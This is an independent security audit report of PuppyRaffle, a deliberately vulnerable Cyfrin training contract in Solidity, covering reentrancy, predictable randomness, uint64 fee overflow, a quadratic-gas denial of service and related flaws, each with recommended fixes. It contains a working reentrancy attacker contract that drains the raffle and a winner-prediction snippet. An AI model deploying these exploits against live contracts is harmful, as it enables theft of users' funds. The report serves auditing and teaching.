# PuppyRaffle — Security Audit Report

**Auditor:** Bores (independent)
**Date:** 11 Jun 2026
**Commit reviewed:** Cyfrin First Flight #4 (4-puppy-raffle-audit)
**Scope:** `src/PuppyRaffle.sol` (216 SLOC)
**Methodology:** manual review + Foundry PoCs
**Compiler:** solc 0.7.6

---

## 1. Executive Summary

| Severity | Count |
|---|---|
| **High** | **3** |
| **Medium** | **2** |
| Low | 1 |
| Informational | 2 |

Three critical flaws allow an attacker to: (1) drain the entire contract via reentrancy, (2) predict and control the winner via on-chain randomness, and (3) silently lose protocol fee revenue via integer overflow. Two medium findings enable griefing: a quadratic gas DoS on entry, and an ambiguous return value that can trigger an incorrect refund for player #0.

---

## 2. Findings

### [H-01] Reentrancy in `refund()` drains entire contract balance

**Severity:** High
**CVSS estimate:** 9.1 (AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:H)
**Affected:** `PuppyRaffle.sol#L96-L105`

#### Description

`refund()` sends ETH to `msg.sender` **before** zeroing out `players[playerIndex]`. A malicious contract can re-enter `refund()` in its `receive()` hook, draining all funds before the state update runs.

```solidity
101:    payable(msg.sender).sendValue(entranceFee);   // <-- ETH sent first
102:
103:    players[playerIndex] = address(0);            // <-- state cleared after
```

#### Proof of Concept

```solidity
contract ReentrancyAttacker {
    PuppyRaffle public raffle;
    uint256 public fee;
    uint256 public myIndex;

    function enter() external {
        address[] memory ps = new address[](1);
        ps[0] = address(this);
        raffle.enterRaffle{value: fee}(ps);
        myIndex = raffle.getActivePlayerIndex(address(this));
    }

    function attack() external { raffle.refund(myIndex); }

    receive() external payable {
        if (address(raffle).balance >= fee) {
            raffle.refund(myIndex); // re-enters before state is cleared
        }
    }
}
```

**PoC result (forge test -vvvv):**
- Contract had 5 ETH (4 honest players + 1 attacker)
- After attack: contract balance = 0, attacker profit = 4 ETH from a 1 ETH entry

#### Recommendation

Apply checks-effects-interactions: zero out the player slot before sending ETH.

```diff
 function refund(uint256 playerIndex) public {
     address playerAddress = players[playerIndex];
     require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
     require(playerAddress != address(0), "PuppyRaffle: Player already refunded");

+    players[playerIndex] = address(0);
+    emit RaffleRefunded(playerAddress);
     payable(msg.sender).sendValue(entranceFee);
-
-    players[playerIndex] = address(0);
-    emit RaffleRefunded(playerAddress);
 }
```

Alternatively add a `nonReentrant` modifier (OZ ReentrancyGuard).

---

### [H-02] `selectWinner()` uses fully predictable on-chain randomness

**Severity:** High
**CVSS estimate:** 8.1 (AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:H/A:N)
**Affected:** `PuppyRaffle.sol#L128-L129`, `L139`

#### Description

The winner index is computed as:

```solidity
uint256 winnerIndex =
    uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
```

All three inputs are known or influenceable by the caller:
- `msg.sender` — fully controlled by attacker
- `block.timestamp` — known to the second before broadcast
- `block.difficulty` — public, and on PoS chains (`PREVRANDAO`) can be influenced by the proposer

An attacker can simulate the call off-chain, check whether their address is the winner, and only broadcast if it is (griefing = no-cost retries until winning index matches their slot).

#### Proof of Concept

```solidity
// Off-chain prediction before calling selectWinner():
address attacker = address(0xDEAD);
uint256 predictedIndex =
    uint256(keccak256(abi.encodePacked(attacker, block.timestamp, block.difficulty))) % 4;
address predictedWinner = players[predictedIndex];

vm.prank(attacker);
raffle.selectWinner();
assertEq(raffle.previousWinner(), predictedWinner); // PASSES
```

#### Recommendation

Use Chainlink VRF v2 for verifiable on-chain randomness. There is no safe substitute using only on-chain data.

```solidity
// Minimal VRF v2 integration sketch
import "@chainlink/contracts/src/v0.8/VRFConsumerBaseV2.sol";

contract PuppyRaffle is ERC721, Ownable, VRFConsumerBaseV2 {
    // requestRandomWords() triggers selectWinner logic in fulfillRandomWords()
}
```

---

### [H-03] `uint64` cast truncates `totalFees` — protocol loses fee revenue silently

**Severity:** High
**CVSS estimate:** 7.5 (AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H)
**Affected:** `PuppyRaffle.sol#L30`, `L134`

#### Description

```solidity
30:    uint64 public totalFees = 0;
...
134:   totalFees = totalFees + uint64(fee);
```

`uint64` max ≈ 18.44 ETH. With 100 players at 1 ETH entrance fee, 20% fee = 20 ETH — this overflows. The excess wraps silently, corrupting `totalFees` and causing `withdrawFees()` to revert (balance check mismatch) or under-withdraw.

#### Proof of Concept

**PoC result (forge test -vvvv):**
- 100 players × 1 ETH = 100 ETH total; expected fee = 20 ETH
- Stored `totalFees` after overflow = 1.553 ETH
- **Lost to overflow = 18.44 ETH**

#### Recommendation

Use `uint256` for `totalFees`. The `uint64` packing with `feeAddress` saves one storage slot but sacrifices correctness.

```diff
-   uint64 public totalFees = 0;
+   uint256 public totalFees = 0;
...
-   totalFees = totalFees + uint64(fee);
+   totalFees = totalFees + fee;
```

---

### [M-01] O(n²) duplicate check in `enterRaffle()` enables gas-based DoS

**Severity:** Medium
**CVSS estimate:** 5.3 (AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L)
**Affected:** `PuppyRaffle.sol#L86-L90`

#### Description

```solidity
for (uint256 i = 0; i < players.length - 1; i++) {
    for (uint256 j = i + 1; j < players.length; j++) {
        require(players[i] != players[j], "PuppyRaffle: Duplicate player");
    }
}
```

Each new entry triggers a comparison against all existing entries. Cost scales quadratically with player count. At 105 players, a single new entry costs 4.7M gas vs 162k at 5 players — a **29× increase**.

An attacker can fill the raffle with many addresses (each via separate wallets, which is cheap on L2s), making subsequent entries prohibitively expensive and blocking honest users.

**PoC result:**
- Gas @ 5 players: 162,142
- Gas @ 105 players: 4,708,979 (~29× increase)

#### Recommendation

Replace the nested loop with a `mapping(address => bool)` seen-set, giving O(1) lookup per entry.

```solidity
mapping(address => bool) private s_playerEntered;

for (uint256 i; i < newPlayers.length; i++) {
    require(!s_playerEntered[newPlayers[i]], "PuppyRaffle: Duplicate player");
    s_playerEntered[newPlayers[i]] = true;
    players.push(newPlayers[i]);
}
```

Clear the mapping when `players` is deleted after `selectWinner()`.

---

### [M-02] `getActivePlayerIndex()` returns 0 for non-existent players — ambiguous with player at index 0

**Severity:** Medium
**CVSS estimate:** 4.3 (AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:N)
**Affected:** `PuppyRaffle.sol#L110-L117`

#### Description

```solidity
function getActivePlayerIndex(address player) external view returns (uint256) {
    for (uint256 i = 0; i < players.length; i++) {
        if (players[i] == player) { return i; }
    }
    return 0; // <-- same as valid index 0
}
```

A caller cannot distinguish "player is at index 0" from "player is not in the raffle". A non-participant who blindly calls `refund(0)` gets rejected (correct), but any UI or contract building on this return value will misread the state.

**PoC result:**
- `getActivePlayerIndex(players[0])` → `0`
- `getActivePlayerIndex(address(0xDEAD))` → `0`
- Indistinguishable.

#### Recommendation

Return a sentinel (e.g. `type(uint256).max`) for "not found", or revert:

```solidity
function getActivePlayerIndex(address player) external view returns (uint256) {
    for (uint256 i; i < players.length; i++) {
        if (players[i] == player) return i;
    }
    revert("PuppyRaffle: Player not active");
}
```

---

### [L-01] `withdrawFees()` can be permanently bricked by donating ETH

`withdrawFees()` requires `address(this).balance == uint256(totalFees)`. Any ETH sent directly to the contract (via `selfdestruct` or coinbase) bypasses this invariant, permanently locking fees.

Replace the strict equality with `>=` and track fees separately from prize pool.

---

### [I-01] Solidity 0.7.6 — no built-in overflow protection

Pre-0.8 Solidity has no automatic overflow revert. Combined with H-03, this is a live risk. Upgrade to `^0.8.20` or use SafeMath throughout.

### [I-02] Weak rarity RNG reuses the same entropy source

```solidity
139: uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;
```

`block.difficulty` is the same value used for winner selection. A miner/proposer who manipulates PREVRANDAO for the winner also controls rarity. Decouple entropy sources or use VRF for both.

---

## 3. Summary Table

| ID | Title | Severity |
|---|---|---|
| H-01 | Reentrancy in `refund()` drains contract | High |
| H-02 | Predictable on-chain randomness in `selectWinner()` | High |
| H-03 | `uint64` overflow silently loses fee revenue | High |
| M-01 | O(n²) duplicate check — gas DoS | Medium |
| M-02 | `getActivePlayerIndex()` ambiguous return 0 | Medium |
| L-01 | `withdrawFees()` locked by direct ETH donation | Low |
| I-01 | Solidity 0.7.6, no native overflow protection | Info |
| I-02 | Rarity RNG shares entropy with winner RNG | Info |

---

## 4. Test Output

```
forge test --match-path test/PuppyRaffleAuditPoCs.t.sol

Ran 5 tests for test/PuppyRaffleAuditPoCs.t.sol:PuppyRaffleAuditPoCs
[PASS] test_H01_reentrancy_drains_contract()   gas: 734,292
[PASS] test_H02_predictable_winner()           gas: 286,623
[PASS] test_H03_totalFees_overflow_truncation() gas: 9,279,726
[PASS] test_M01_DoS_via_quadratic_duplicate_check() gas: 11,820,555
[PASS] test_M02_active_index_returns_zero_for_nonexistent_player() gas: 162,769

Suite result: ok. 5 passed; 0 failed; 0 skipped
```

Key numbers from traces:
- H-01: contract drained 5 ETH, attacker profit = 4 ETH from 1 ETH entry
- H-03: expected fee 20 ETH, stored 1.553 ETH → 18.44 ETH lost to overflow
- M-01: gas 162k → 4.7M at 105 players (29× increase)

---

## 5. Disclosure

This audit targets a **public Cyfrin First Flight training repo** (`Cyfrin/4-puppy-raffle-audit`), a known-vulnerable contract maintained for educational use. All testing performed in a local Foundry environment. No production deployment tested.
